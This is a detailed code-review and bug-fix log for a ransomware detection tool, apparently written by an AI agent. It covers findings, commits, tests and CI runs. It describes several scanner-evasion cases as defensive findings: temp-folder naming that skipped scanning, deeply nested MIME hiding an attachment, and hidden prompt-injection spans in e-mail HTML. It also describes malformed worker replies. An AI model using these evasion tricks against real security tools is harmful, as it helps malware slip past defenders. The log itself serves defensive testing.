`integration.py` 204, `state.py` 154, `widgets.py` 110, `common.py` 73, `gui.py` 30).
The page modules follow in part 3.4.

| Check | Result |
|---|---|
| exploratory `mypy --check-untyped-defs` over `gui.py` and `aegis_gui` (counted, not fixed) | 14 errors in 5 files (`state.py` 6, `settings.py` 3, `app.py` 2, `integration.py` 2, `widgets.py` 1): missing annotations, `winreg` names on macOS, `store` reassigned after a `None` default. None is a defect on its own |
| threads and Tk | the canary check and the outbox and cloud deliveries run in daemon threads and hand results back through `self.bus` (a queue) that `_poll` reads on the Tk thread; scans go through the controller and the log through a queue handler. No Tk call from a worker thread was found |
| settings | `gui_settings.json` holds only folders, extensions, interval and switches, written through a temporary file; secrets go to the OS keyring and never to `.env` (`integration.SECRETS`); every change is validated with `validate_config` before anything is saved |
| `apply_settings` number fields | `_convert` catches `ValueError` only: `"inf"` or `"1e400"` in a number field raises `OverflowError` out of the save handler, so no message is shown. CR-30 |
| opening links and files | `formatting.open_path` passes a path as one argument to `open` or `xdg-open` (no shell). The detail window's "Open VirusTotal report" passes `vt["permalink"]` to `webbrowser.open` unchecked; the engine builds it from the hash, but the Reports page also shows saved report files, whose `permalink` is not checked to be an `https://www.virustotal.com/` address. On macOS `webbrowser.open` goes through `open`, which also starts other URL schemes. CR-30 (defence in depth: the report folder is the user's own) |
| "Open folder" of a mailbox result | `open_path(Path(file_path).parent)` with an `imap://...` path opens `imap:/...`, a mail URL, not a folder. Part of CR-30 |

### Part 3.4: R2 review of `aegis_gui/pages/`

Read at `4c69c92` (1,678 lines in 11 modules; `protection.py` 319, `settings.py` 292,
`dashboard.py` 275, `outputs.py` 232 are the largest).

| Check | Result |
|---|---|
| destructive actions | removing canaries, restoring a quarantined file, deleting one permanently and replacing the vault key each ask first (`messagebox.askyesno`); restore and delete errors are shown, not raised. Deploying canaries needs a scan folder that exists |
| key backup | export asks for the passphrase twice (10 or more characters); import with a different key installed asks before replacing and keeps the old key as `.bak` |
| network and slow work | the e-mail and upload tests (`outputs.py`) and autostart changes (`settings.py`) run in threads and report through `app.bus` |
| hash-database import (`database.py`) on the Tk thread | 300,000 rows (14 MB) validated and copied in 0.24 s: no freeze worth moving. `RansomwareScanner.import_hash_database` assumes the data folder exists: called directly on a fresh home it fails with `No such file or directory: ...data_file.csv.tmp`; the CLI and the GUI create the folder first, so users are not affected. Added to CR-30's fix list |
| Reports page | lists at most 120 files; a `.json` report is shown as a summary plus its first 60,000 characters, other files as text; read errors are shown in the viewer. Files are read whole before the cut, which is fine for the app's own reports |
| automatic-quarantine choice | written to `.env` from a fixed list of choices and applied to the running scanner |
| secrets on the Outputs page | entry fields are cleared after saving; stored values are shown masked (`mask_key`) |

No new finding in the pages.

### Part 3.5: R3 review of `tools/`

Read at `f6bca2d` (1,432 lines in 8 tools). Their behaviour was exercised in part 2.18.

| Check | Result |
|---|---|
| exploratory `mypy --check-untyped-defs tools` | 6 errors in 3 files: dict value types in `calibrate_weights.py` and `profile_layers.py`, a global scanner typed optional and an unannotated set in `evaluate.py`. No defect behind them |
| external commands | only `refresh_locks.py`: `uv pip compile` and `pip-audit --disable-pip --require-hashes` as argument lists (no shell), writing only to an output folder that may not be the repository; tracked locks are never touched. It resolves for Python 3.12 (`--python-version 3.12`), which is why the locks have no Python 3.14 wheel for `yara-python` (CR-25) |
| sample handling | `evaluate.py` and `calibrate_weights.py` scan in a `spawn` pool with the cache, sandbox, VirusTotal and LLM off unless asked, and the product's per-worker memory limit; on macOS no memory limit applies (documented in the code, L-C9). `profile_layers.py` scans in this process and is meant for benign folders. `build_fuzzy_db.py` only reads bytes and writes digests. `mbox_to_eml.py` only splits the mailbox |
| `calibrate_weights.py` proposals | each proposed weight is clamped with `max(0.0, min(100.0, w))`; a NaN coefficient would become 100 there (`min(100.0, nan)` is 100.0). Seen by reading, not reproduced; added to CR-24's fix list |
| `splits.py` | deterministic family-grouped split (SHA-256 of seed and group); the label-layout gap is CR-24 |

No new finding in this part.

### Part 3.6: R3 review of `deploy/` scripts

Read at `9ca4bc0`: `backup.sh` 53, `restore.sh` 57, `check-deployment.sh` 60,
`kubernetes/content-update.sh` 106, `kubernetes/verify-cluster.sh` 572 lines; `isolation_check.py` 205,
`kubernetes/base/isolation_gate.py` 350, `kubernetes/check_manifests.py` 563 lines. Nothing was run
against Docker or a cluster (decision 3); `bash -n` is clean on every script.

| Check | Result |
|---|---|
| `restore.sh` order | each volume is emptied (`find /v -mindepth 1 -delete`) before its archive is unpacked; a corrupt or truncated `.tar.gz` therefore leaves the live volume empty. The archive is never tested first (`tar -tzf`). CR-31 |
| `backup.sh` file modes | `umask 077` covers files made by the script, but the volume archives are written inside `docker run --user 0` with the image's umask, so on Linux they are root-owned with default modes. CR-31 |
| `&&` lists under `set -e` | safe in both scripts: a failing step still fails the script |
| `check-deployment.sh` | its `chmod 0644` acts only on a temporary copy of the secrets |
| `content-update.sh` | names `--context` and namespace on every call, asks first, validates image and ConfigMap names and the pack size (900,000 bytes), scales the Deployment back in an `EXIT` trap; the Job has `backoffLimit: 0`, `activeDeadlineSeconds: 600`, `restartPolicy: Never` |
| `verify-cluster.sh` | `set -uo pipefail` (no `-e`, each check is counted); every `kubectl` call names `--context` and namespace; a Pod is deleted only after its ReplicaSet owner is checked; temporary objects and marker files are removed in an `EXIT` trap |
| `check_manifests.py` | `yaml.safe_load_all` only |
| `isolation_gate.py` write probe | removes its probe file if the write succeeds. `isolation_check.py` instead appends `x` to the real `allowlist.txt` when the content mount is writable, so a failed check leaves the allowlist changed. Added to CR-31 |
| exploratory `mypy --check-untyped-defs` on the three Python files | 1 error: `RESULTS` in `isolation_check.py` needs an annotation. No defect behind it |

One new finding: CR-31.

### Part 3.7: R4 review of the files changed after the audit

Read `git diff 75e59e0..7f9a850` outside `docs/` (69 files, +2,505 and -150): the detector, engine,
core and API changes, `RansomwareScanner.py`, the deploy scripts (part 3.6) and the new workflows and
`.github/` helpers. The 16 test files changed in that range were run in a detached worktree with a
temporary home: 422 passed, 8 skipped.

| Change | Result |
|---|---|
| `core/http.SharedRateLimiter` (E4) | file created `0600`, read and written under `flock` (`msvcrt.locking` on Windows); a value more than an hour ahead is ignored; any file error falls back to the per-process pace. Sound |
| `core/folder_watch._in_own_temp_folder` (A4) | narrows the old rule (any path part starting `hrd_` was skipped) to folders inside the system temp folder. Still decided by name only: a file at `$TMPDIR/hrd_evil/payload.exe` or `$TMPDIR/x/hrd_a/b.exe` returns `True` and is not scanned by the folder monitor, and any program can make such a folder. On Windows the temp folder is inside the user's home, which users may watch. CR-32 |
| `detectors/pe_analysis` signature past the read (D8) | reads the 9-byte `WIN_CERTIFICATE` header from disk only when the read was cut; same M23 test as before |
| `detectors/container_extractor` (D11) | decompressed `Scripts`/`Payload` streams count against the byte budget whether or not their cpio is readable; a stream expanded by the XAR layer is counted for both decompressions, which errs toward "too large", never toward a missed member |
| `detectors/macro_analysis` windowed import | stands in `os.devnull` for missing `stdout`/`stderr` during the `olevba` import and puts `None` back after |
| `detectors/embedded_content`, `script_analysis`, `engine/completeness` (D7, D10) | skipped installer streams, notebooks past 64 MiB, script text past the read and a locked member past the 200 listed now show as partial or locked |
| `detectors/emulation` (D9) | a `.jse` without an encoded block is emulated as plain script |
| `engine/workers`, `helper_processes` (PR-M1) | Windows job adds `JOB_OBJECT_LIMIT_JOB_MEMORY`; on macOS the watchdog adds tracked helpers that are still the same process |
| `engine/validation._worker_memory` (WM-1) | refuses `0 < WORKER_MEMORY_MB < 1024` on Linux with isolation on |
| `core/rulepack._public_keys` (A5) | a malformed key is skipped with a warning; no valid key still refuses a signed pack |
| `api/limits.env_number`, `SAFE_EXT` (A7) | one copy shared by the API and the intel service; same checks |
| `RansomwareScanner._allow_file` | reads the last byte in binary mode before appending |
| new workflows (`b4-validation`, `desktop-platforms`, `k8s-verify`, `rerun-unstarted`) | `contents: read` or `permissions: {}` with job-level grants; actions pinned by SHA; `workflow_dispatch` inputs reach shell only through `env`; `rerun-unstarted` runs from the default branch, checks out no code from the triggering run and stops at the third attempt |
| exploratory `mypy --check-untyped-defs` on six changed modules | no issues |

One new finding: CR-32.

### Part 3.8: R5 review of `engine/workers.py`

Read at `14d58e1` (1,465 lines; branch coverage 93% after part 1.4). Exploratory
`mypy --check-untyped-defs engine/workers.py`: no issues.

| Check | Result |
|---|---|
| parent reads a worker message | `recv_bytes(MAX_REPLY_BYTES)`, then JSON, then `check_reply` before any field is used; a message over the limit is refused without being read into memory |
| message shapes | every kind has a fixed shape (`ready`/`clear` without payload, `error` text cut to `MAX_ERROR_CHARS`, log records without `args`, `exc_info` or dunder keys, container signals rebuilt through their dataclass, sandbox task ids bounded, provisional results naming their stopped layers at `timeout`, a snapshot for another file refused) |
| a member contribution with `points: 10**400` (an integer JSON can carry) | `math.isfinite` raises `OverflowError`, not `InvalidReply`; `_receive` turns any other exception into `dead`, so the file still fails closed, but it is reported as a dead worker, not as an invalid reply. CR-33 |
| `risk_score` of an `ok` result | type and finiteness are checked, not range: `-10**30` is accepted. A worker that lies can already claim a clean verdict (H6 residual), so this adds no evasion; it can put an out-of-range score into reports. CR-33 |
| time and memory limits | checked after every progress message, so a chatty worker cannot run past them; on macOS the watchdog counts the worker's tracked helpers (part 3.7) |
| stopping a worker | macOS: verified descendant generations; other POSIX: its own process group (`setpgid(0, 0)`, signalled only when the worker leads it); Windows: Job Object with kill-on-close. The worker's temp folder is removed by the parent |
| stale-folder sweep | only `aegis_worker_<pid>_*` folders whose pid is not alive (in doubt: alive; Windows `OpenProcess` access-denied counts as alive); `shutil.rmtree(..., ignore_errors=True)` does not follow a symlinked folder |
| start failure | closes both pipe ends and removes the new temp folder, since no live pid would protect it from the sweep |

One new finding: CR-33.

### Part 3.9: R5 review of `detectors/container_extractor.py`

Read at `16ed817` (1,172 lines; 88% line coverage in part 1.4). Behaviour against archives was
exercised in part 2.7; this part reads the code paths.

| Check | Result |
|---|---|
| where members are written | every member gets its own numbered folder in a `hrd_unpack_` sandbox, under a flattened name (`_target`: base name only, unsafe characters replaced, right-to-left mark removed, Windows device names and dot-only names replaced); the sandbox is removed when the `with` block ends, also after an exception |
| path and link checks | `_admit` refuses unsafe paths and link entries for every format before extraction; 7-Zip images are streamed with `7z e -so` one regular file at a time, so 7-Zip never writes a file |
| byte budget | ZIP and image members are streamed through the budget and cut as soon as they pass it; declared sizes, member count and per-member ratio are checked first. 7z (`py7zr` 1.1.4) writes the admitted members itself and the real size is checked afterwards, so its bound relies on `py7zr` keeping to the declared sizes, which `_limits_ok` has already checked against the budget. Not tested with a lying header here |
| 7z results | a member is taken only if its resolved path is inside the raw folder, is a regular file and not a link |
| passwords | per-thread extra passwords (from the e-mail) first, then the defaults and the archive's name; every attempt is inside the worker's time limit |
| nesting | depth over `max_depth` marks a bomb; disk images nest at most two levels |
| failures | any exception while walking marks the rest of the archive unreadable and the scan goes on with what was read |

No new finding in this part.

### Part 3.10: R5 review of `RansomwareScanner.py`

Read at `b3e74a4` (1,139 lines). The autostart and shortcut commands were read, not run (standing
constraint). CLI probes ran in a detached worktree with a temporary home.

| Check | Result |
|---|---|
| external commands | `launchctl`, `systemctl --user` and `crontab` as argument lists, no shell; the launchd plist is written with `plistlib` (L-C5) |
| paths written into start-up entries | the cron line, the systemd `ExecStart` and the Linux `.desktop` `Exec` put the interpreter and script paths in double quotes without escaping `%`. Cron turns `%` into a newline, systemd expands `%` specifiers and `.desktop` files treat `%` as a field code, so an install path holding `%` gives a broken start-up entry. Seen by reading, not run. CR-34 |
| `--resume-pid abc` | `ValueError` traceback (exit 1) instead of a message; `--resume-pid 99999999` is refused with a clear line |
| `--import-database` | a missing file gives a clear error; a file with only the header (`FileName,md5Hash,Benign`) is accepted as "validated, 0 entries" and replaces the working hash database. Rows are counted, not checked. CR-34 |
| containment release | resumes only pids the tripwire recorded; unlocking is logged with the user name |
| exploratory `mypy --check-untyped-defs` | 22 errors, mostly `CONFIG` values typed `object` and `sys.stdout.reconfigure`; no defect behind those read |

One new finding: CR-34.

### Part 3.11: R5 review of `detectors/mail_analyzer.py`

Read at `181d476` (1,079 lines). Mail behaviour was exercised in part 2.7; inert test messages
were built in the scratch folder and deleted.

| Check | Result |
|---|---|
| attachments on disk | each in its own numbered folder of a `hrd_mail_` sandbox under a flattened name (base name, right-to-left mark removed, unsafe characters replaced, leading dots and device names removed); the sandbox is removed when the `with` block ends |
| limits | message size checked before reading; attachment count and total bytes bounded, and anything over them is reported as `attachments_skipped`, which makes the scan partial (`engine/completeness`); body text cut at 200,000 characters and reported |
| charsets | punycode replaced (M22), `idna` and undefined charsets fall back to UTF-8 (M33) |
| attached messages | `message/rfc822` parts are saved as `.eml` so the pipeline scans them with their own verdict; Outlook items nest at most 3 levels |
| deep MIME nesting | an EML with an `.exe` attachment inside 900 nested `multipart/mixed` levels is read and the attachment found; at 2,000 levels `_leaf_parts` (recursive) raises `RecursionError` after 0.14 s, the message is reported "not analysed" (partial) and the attachment is not scanned. The standard parser had read it. CR-35 |
| errors | any exception while analysing is kept as `mail.error` and shown as partial, not as clean and complete |

One new finding: CR-35.

### Part 3.12: R5 review of the least-covered modules

The modules under 86% in part 1.4 that no earlier part read in full: `core/containment.py`,
`detectors/fuzzy_hash.py`, `engine/config.py`, `engine/fsutil.py`, `engine/logs.py` and
`core/tools.py`. Their own tests were run with coverage in a detached worktree at `442ea82`
(temporary home): 85 passed, 2 skipped. The coverage of that selection alone is lower than the
whole-suite numbers of part 1.4 (containment 81%, fuzzy hash 72%, config 70%, fsutil 68%,
logs 77%, tools 84%); the uncovered lines were read.

A first attempt passed a glob that matched no file, so pytest started the whole suite (in the
worktree, temporary home); it was stopped at once and rerun with an explicit file list. My
mistake, no effect outside the scratch folder.

| Module | Uncovered lines read | Result |
|---|---|---|
| `core/containment.py` | 612-701: Windows process table, `NtSuspendProcess`/`TerminateProcess`, Restart Manager holders | Windows-only; checked by the Windows CI jobs, not on this Mac. A pid is signalled by number after the holder list is read, so pid reuse in that short window is possible (Restart Manager returns a start time that is not compared). Known race, noted as a residual, not a new finding |
| | protection checks | own pid and its parent, pids 0, 1 and 4, critical Windows processes, protected names, other users' processes and root-owned system binaries are never stopped |
| `detectors/fuzzy_hash.py` | file read errors, matching loop | read errors give no digest instead of an exception; a malformed signature database is logged and treated as empty; matches need the digest within the configured distance or similarity |
| `engine/config.py` | rules folder lookup, runtime setup | rules from `rules/` beside the code, else the installed `aegis_sentinel_rules` package; `init_runtime` runs once and logs only where each secret came from, not its value |
| `engine/fsutil.py` | `open_regular` errors, `write_atomic` failure clean-up | the file type is checked on the opened descriptor (a FIFO swapped in is refused); the temporary file is removed when the write fails |
| `engine/logs.py`, `core/tools.py` | handler set-up, tool lookup fallbacks | no defect found |

No new finding in this part.

### Part 3.13: findings into the register

CR-1 to CR-35 were written into [FINDINGS_REGISTER](FINDINGS_REGISTER.md) section 7, with a
category and a proposed Stage 4 batch each; the batches are in the plan's section 12.1.
No code was changed. Stage 4 waits for decision 5.

### Part 3.13 follow-up (2026-12-08): CR-36

Two notes from parts 3.9 and 3.12 were checked again before Stage 4.
`detectors/container_extractor._stream_into` is an ordinary method (the `@staticmethod` at
line 560 belongs to `_target`), so ZIP members are written through it as intended: no
finding. The pid-reuse residual of part 3.12 in `core/containment.signal_processes` was
reclassified as CR-36 (batch 4.4): the Restart Manager `ProcessStartTime` is read and not
compared, and on POSIX nothing ties the pid to the holder found, so a reused pid could be
stopped. Read only; no code changed.

### Part 4.1: missed malicious input and scoring (branch `fix/4.1-missed-malicious`)

Decision 5: on 2026-12-08 the owner answered "continue" to the batches of the plan's
section 12.1. Every fix started with a failing test (run against the code before the fix);
detection changes were compared on 60 inert files (the 13 corpus files, every example in
`tests/fp_examples.py` and `tests/sy_examples.py` as written, and each `fp_examples` text as a
`.docx`), scanned in-process with the LLM off, before and after each commit. Temporary home,
null keyring.

| Finding | Commit | Before | After | Tests |
|---|---|---|---|---|
| CR-32 | `cb63e43` | a payload in `<temp>/hrd_evil/`, `aegis_worker_1_x/`, `aegis_api_x/` or `hrd_unpack_x/` was never scanned; the old A4 test passed only through the bug (a watched folder named `aegis_worker_1` under the system temp folder was skipped) | scanned; only folders recorded by `detectors/own_temp.make` (and what is inside them) are skipped | `tests/test_folder_monitor.py`: 2 failed before, 15 passed after |
| CR-35 | `d524690` | 2,000 nested multiparts: `RecursionError`, "not analysed", the `.exe` attachment not scanned | attachment found and scanned, body read, `structure_not_kept` makes the scan partial | `tests/test_mail_analyzer.py` (new test failed before) |
| CR-12 | `c71d77b` | scanned ransom note (page image), LLM off: `Clean` 0, `complete`; with OCR missing, no reason given | OCR whatever the LLM setting: `Ransom_Note_Language` from the text, risk 40 (as the same text in `.txt` and a text PDF); OCR missing: partial with a reason; `--capabilities` has `ocr` | `tests/test_ocr_text_layers.py`: 4 failed before, 4 passed after |
| CR-9 | `bacd472` | `display:none` injection span in a mail HTML body: `Clean` 0; in a web page: `suspicious` 15 | `confirmed` (risk 50 or more); a newsletter preheader hidden without injection phrasing: 0, not hidden content | `tests/test_html_hidden_injection.py` (new) |
| CR-7 | `d32d227` | random bytes as `.xlsx`/`.docx`/`.pptm`: `encrypted_content` 70 and `partial` (macro parser error) | 70 and `complete`; a macro error on real Office content is still partial | `tests/test_encrypted_content_status.py` |
| CR-8 | `d12e376` | unsigned injector, packed: `Medium` 40; with writable code: `Medium` 30 | `High` 60 and 50 (`pe_injection_corroborated` 20); injection alone stays `Low` 20; signed packed stays 40 | `tests/test_scoring_context.py` |
| CR-10 | `d12e376` | ISO with a program attached to an e-mail: `Critical` 80 (`mail_risky_attachment` 45 plus the member); ISO alone 35, as a ZIP | no change; a test locks both | `tests/test_scoring_context.py` |
| CR-6 | `984cf15` | a clean 80-line memo built on the same template as a TLSH signature: `fuzzy_family_match` 55, `High` (part 2.3: 72 at distance 16) | `Medium` 45 (`W_FUZZY_DOCUMENT_ALONE`); a program variant stays 72; a document with other hard evidence keeps the full weight. Owner's choice on 2026-12-08: the mix (cap documents only; threshold unchanged, since any distance up to 50 already gets full confidence) | `tests/test_fuzzy_document_cap.py`: 5 failed before, 5 passed after |

The password-protected `.docx` case of CR-7 no longer reproduces: with a candidate password
the embedded layer decrypts it and the scan is complete (risk 11, ML).

First text-YARA attempt (CR-12) scanned extracted document text under the document's own
extension. The comparison showed four harmless advisories as `.docx` at 90
(`Ransomware_Shadow_Copy_Deletion`): the rules' prose guards key on `file_ext`. The text is
now scanned as `txt`; each example as `.docx` then scores as its own text file does
(`harmless-advisory` 40 through `Ransom_Note_Language`, the same as `advisory.html` before
the change). Corpus comparison after each commit:

| Commit | Files changed (of 60) |
|---|---|
| CR-12 | 4 harmful texts as `.docx` 0 to 65, 73, 90, 65; `harmless-advisory.docx` 0 to 40 (as its `.html`); corpus unchanged |
| CR-9 | none |
| CR-7 | `corpus-budget.xlsx` partial to complete (70 both) |
| CR-8 | none |
| CR-6 | none (no fuzzy signature matches the 60 files) |

Correction to part 3.11: it said Python's parser had read the 2,000 levels and only
`_leaf_parts` failed. The parser itself raises `RecursionError` near 1,000 levels (900 read,
1,000 failed, on this Mac); 3.11's description of the cause was wrong, its result (attachment
not scanned) right. The fix handles both: a flat read when the parser fails, and a walker
without recursion.

Whole branch at `984cf15` (detached worktree, temporary home): full suite 2,467 passed,
10 skipped, 0 failed in 10 min 36 s (at `d12e376`, before CR-6: 2,462 passed, 10 skipped).
`ruff check .`, `mypy` (71 source files) and `bandit -q -r ... -ll`, as in the quality
workflow: clean. Pull request
[#77](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/77), base
`review/code-review-2026-12-07`, not merged. Not run here: the CI jobs on Windows and Linux.

### Part 2.20 rerun (2026-12-08): F15 Docker deployment

Decision 3 answered: Docker Desktop started on this Mac (client and server 29.9.3, Compose
v5.7.0). `bash deploy/check-deployment.sh` at `cd7cbf1` (detached worktree) built
`aegis-sentinel:4.9.0` and `aegis-sentinel-proxy:4.9.0` and passed in 2 min: 37 checks
PASS, 0 FAIL. The analysis container has no route and cannot reach 1.1.1.1, 8.8.8.8 (TCP
and UDP), the cloud metadata address, the Docker gateway, an IPv6 address or DNS; the intel
service answers only with the token (401 without it), has no `/v1/fetch`, `/v1/proxy` or
`/v1/http` (404), validates input (422) and refuses unknown e-mail fields (403). Both
containers run without root, without capabilities, with `no-new-privileges`, seccomp, a
read-only root and a `noexec,nosuid` `/tmp`; the detection content and the allowlist are
read-only. Through the TLS proxy `/ready` is 200 with every required layer up, a scan
returns Clean complete with LLM, VirusTotal and sandbox off, no result cache is left in the
analysis container and `/version` without a token is 401. No new finding.

### Part 2.17 on-screen pass (2026-12-08): F12 GUI

Decision 4 answered. The GUI ran from `cd7cbf1` with a temporary home and `LLM_PROVIDER=none`,
and every page was opened on screen (Dashboard, Scan, Monitoring, Protection, Alerts and
cloud, Reports, Database, Logs, Settings) without starting a scan, autostart, a shortcut,
canaries or a lock. The pages show the expected state for an empty home: hash database not
imported, 5 YARA files compiled, VirusTotal key missing, LLM disabled, canaries not deployed,
an empty vault, the missing `Downloads` folder marked "missing", and Diagnostics listing
each layer that is off and why. `gui.log` holds no error. Finding: the Logs page opens
scrolled sideways, so the start of every line is hidden (`LogsPage.on_show` and `append`
call `see("end")` on a `wrap="none"` text box, which also scrolls to the end of the last
line): CR-37. Not a finding: on a 1389x868 screen the window's bottom edge (the status
line) is under the Dock; the window can be moved and resized.

### Part 4.2: wrong results from bad values (branch `fix/4.2-bad-values`)

Branch from the review branch at `cd7cbf1`, independent of part 4.1. Each fix began with a
test that failed on the code before it:

| Finding | Commit | Before | After |
|---|---|---|---|
| CR-26 | `db366f7` | override weights `NaN`, `-5`, `"x"`, missing or unknown table keys accepted; a NaN contribution made the risk score NaN | `ValueError`, and start-up refuses the file (`WEIGHTS_OVERRIDE=...`); NaN counts at its category cap; the score is clamped to 0 to 100 (10 tests failed before) |
| CR-27 | `64b6696` | severity `"high"`, `"2.5"`, NaN or a list raised, and the whole sandbox report was lost; a text `malscore` raised | severity read as a number, a numeric string or low/medium/high/critical, otherwise 1; a bad `malscore` is 0 (17 test cases, 10 failed before) |
| CR-28 | `20999b3` | `"is_suspicious": "false"` or `"no"` read as suspicious; NaN confidence 1.0; any explanation type and length; no Ollama output limit | JSON boolean or `"true"`/`"false"` only, otherwise no opinion with an error; NaN or infinite confidence refused; explanation a string of at most 2,000 characters; `num_predict` 1000 (14 of 18 cases failed before) |
| CR-29 | `3301900` | `entropy_tail` of a 8.06 MiB file with a random tail: 0.0 (end of the 8 MiB sample) | above 7.5 (the file's real last 4 KiB) |
| CR-33 | `380efc4` | member points `10**400`: `OverflowError`; risk `-1e30`, `100.5` accepted | `InvalidReply`; risk 0 to 100, points 0 to 1,000 (10 cases failed before) |
| CR-34 | `b7c651b` | a header-only import replaced the hash database; `--resume-pid abc`: `ValueError` traceback; `%` copied raw into the unit, `.desktop` and cron lines | import refused, current database kept, refused rows counted; usage error, exit 2; `%%` (systemd, `.desktop`) and `\%` (cron) |
| CR-24 | `5994b23` | a missing `--malicious` folder or `--labels` file: "0 malicious", exit 0; a `sha256,family` file gave no labels; tracebacks for a bad `--features-in` or `--merge`; a NaN coefficient became weight 100 | exit 2 naming the path; both label layouts read, a warning when none was read; clear errors (exit 2); the current weight is kept |

The start-up entries were checked as the generated strings; no autostart was installed.
Corpus of 60 inert files scanned at `cd7cbf1` and at `5994b23`: identical scores, statuses
and YARA rules (no detection weight, threshold or rule changed). Full suite at `5994b23`
(temporary home, LLM off): 2,514 passed, 10 skipped, 0 failed in 10 min 32 s. `ruff check .`,
`mypy` (70 source files) and bandit as in the quality workflow: clean. CHANGELOG `54065ca`.
Pull request [#78](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/78),
base `review/code-review-2026-12-07`, not merged: every CI job passed (Linux, macOS and Windows,
Python 3.9 and 3.12, coverage, lint, deployment, corpus).

### PR #77 CI (2026-12-08): the macOS and Windows hang, found and fixed

On PR #77 the test jobs on macOS (3.9, 3.12) and Windows (3.9, 3.12) stopped at the 25-minute
job limit; Linux passed, and PR #78 (without the 4.1 changes) passed on every platform. Not
reproduced at first on this Mac (Python 3.14.2 and a `uv` 3.12.16). A diagnostic run on a
temporary branch (`diag/4.1-ci-hang`, `faulthandler_timeout=240`, verbose; deleted after) named
the test: `test_mail_html_linear.py::test_hostile_html_is_analysed_in_linear_time[<a]`, held in
the standard `html.parser` called by CR-9's `prompt_guard.html_hidden_injection`.

| Check | Before | After |
|---|---|---|
| Cause | CR-9 read hidden HTML text with the stdlib `HTMLParser`, which is quadratic on unclosed tags before CPython 3.12.11 and 3.9.23. CI's macOS and Windows runners use 3.12.10 and 3.9.13; Linux and this Mac have fixed versions | a linear tag reader in `detectors/prompt_guard.py`: every character read once, attribute values and text unescaped, comments, script and style text skipped, a tag that runs to the end of the input dropped |
| `HTMLParser` on 100 KB of `<a`, Python 3.12.10 (`uv`) | 10.3 s (1 MB: about 17 minutes) | not used |
| New test `test_hostile_html_is_checked_in_linear_time_on_every_python` (9 shapes, 1 MB each, with `>` before, after or not at all), Python 3.12.10 | 7 failed at the 60 s timeout (6 min 40 s for the file) | passed; the two test files in 8 s |
| New test `test_hidden_text_reading_follows_html_tag_rules` | passed on `HTMLParser` (one assertion corrected: `x` and `Ignore` joined form no word) | passed |
| 20,000 random bodies, old reader (`HTMLParser`, Python 3.14) against the new one | | same findings and reasons on all 20,000 |
| Windows run after the fix | | the hang gone; two failures. (1) `test_regex_guard`: the reader's attribute `=` regex took 0.52 s searched over a run of spaces (limit 0.5 s); replaced by a space skip and a character check; every detector pattern now at most 0.006 s here. (2) `test_job_object_caps_the_worker_and_its_helpers_together`: `MemoryError` in the parent under the 400 MB job |
| Cause of (2), a CR-32 regression | `engine.workers` imported `detectors.own_temp`, which runs `detectors/__init__.py` and loads every detector: importing `engine.workers` held 198 MB and 1,806 modules (31 MB and 165 modules on the review branch) | `own_temp` moved to `engine/own_temp.py` (standard library only); new test `test_the_worker_module_does_not_load_every_detector` failed before the move and passes after |
| Full suite | | Python 3.14.2: 2,478 passed, 10 skipped. Python 3.12.10 (`uv`): 2,402 passed, 23 skipped, 1 failed (`test_packaging`: no `setuptools` in that venv). Python 3.9.13 (`uv`, CI's 3.9 dependency set): 2,472 passed, 16 skipped |
| ruff, mypy (71 files), bandit `-ll` | | clean |
| PR #77 CI at `4984451` | | Linux, Windows (3.9, 3.12), macOS 3.12, coverage, lint, audit, corpus and deployment pass. macOS 3.9 was cancelled at the 25-minute limit at 86 % with 5 tests marked failed and no names (the job was cancelled before the summary); it passed here on 3.9.13 in 14.5 minutes and was re-run on CI: passed in 16 minutes. Every PR #77 check is green |

Commits on `fix/4.1-missed-malicious`: `0c89183` (linear tag reader), `2e7ebfe` (the `=` regex),
`4984451` (`own_temp` to `engine`). The file move landed in `2e7ebfe` instead of `4984451`, so
`2e7ebfe` alone does not import; the branch head is correct and the history was not rewritten.
An earlier run's macOS jobs were cancelled without starting (no hosted macOS runner available).

### Part 4.3: reporting, notices and exit codes (branch `fix/4.3-reporting`)

Branch from the review branch at `2e411a7`, independent of parts 4.1 and 4.2. Each fix began
with a test that failed on the code before it:

| Finding | Commit | Before | After |
|---|---|---|---|
| CR-1, CR-17 | `41891f5` | an unreadable or missing scan folder: a log warning, and "No files scanned." when nothing was read; a failed file scan, a JSON Lines file not written and alerts left in the outbox: exit 0 with log lines only; no flush command | the report lists "Folders not read: N" with each path and reason; `deliver()` returns `jsonl_error` and `alerts_undelivered`; `--scan-now` and `--scan-file` print each gap and exit 4 (`EXIT_INCOMPLETE`; exit 3 keeps priority; `--background` keeps running); `--flush-alerts` delivers the outbox once, exit 4 while any alert is queued (9 tests failed before) |
| CR-13 | `a6955f8` | an Ollama or OpenAI read timeout read "unreachable" or "analysis failed"; a too-deep ZIP read "unpacking stopped at the size limits (zip bomb)" | "did not answer within the time limit"; "unpacking stopped: archives nested deeper than 3 levels" (the archive's own `zip_bomb_reason`) (2 tests failed before) |
| CR-15 | `3d15be4` | "Removed N canary file(s)"; a changed canary kept and a renamed one (`.lockbit`) only in the log | `remove_report()`: the CLI and the GUI name the kept and renamed files; neither is deleted (2 tests failed before) |
| CR-16 | `35f9a67` | only a CHM gap sent `incomplete_scan` | every `partial` or `locked` scan notifies, codes `partial_scan`, `locked_content` next to the CHM codes; not for a "layer unavailable" gap (install-wide, in the report header) nor a failed scan (its own `scan_failed`) (3 tests failed before) |
| CR-18 | `0f03706` | `attachment_results[].name` held `.../hrd_imap_<random>/102.eml!/Remittance.pdf` | every text in the result uses `imap://me@example@imap.example/INBOX;UID=102`; both spellings of the temporary path (`/var`, `/private/var`) (1 test failed before) |

Changed expectations, by design: `test_cli_scan_file_goes_through_a_worker` (a timed-out
scan now exits 4); `test_other_partial_scans_send_the_notice_too` (was "send no notice", the
CHM-only rule of L-D7 ii); three stalled-layer tests (`test_sandbox_provisional`,
`test_slow_layer_deadline`, `test_external_deadline`) now also receive the incomplete-scan
notice. Corpus of 60 inert files scanned at `2e411a7` and at `0f03706`: identical output
(scores and statuses). Each of the five commits on its own: `ruff check .` and `mypy` (70
files) clean, tests collect. Full suite at `0f03706` (temporary home, LLM off): 2,459
passed, 10 skipped, 0 failed in 10 min 40 s. bandit as in the quality workflow: clean.
CHANGELOG `2be797d`. Pull request
[#79](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/pull/79), base
`review/code-review-2026-12-07`, not merged: all 12 CI checks passed (Linux, macOS and Windows,
Python 3.9 and 3.12, coverage, lint and types, deployment, dependency audit, corpus).

### Part 4.4: services, settings and files (branch `fix/4.4-services-settings`)

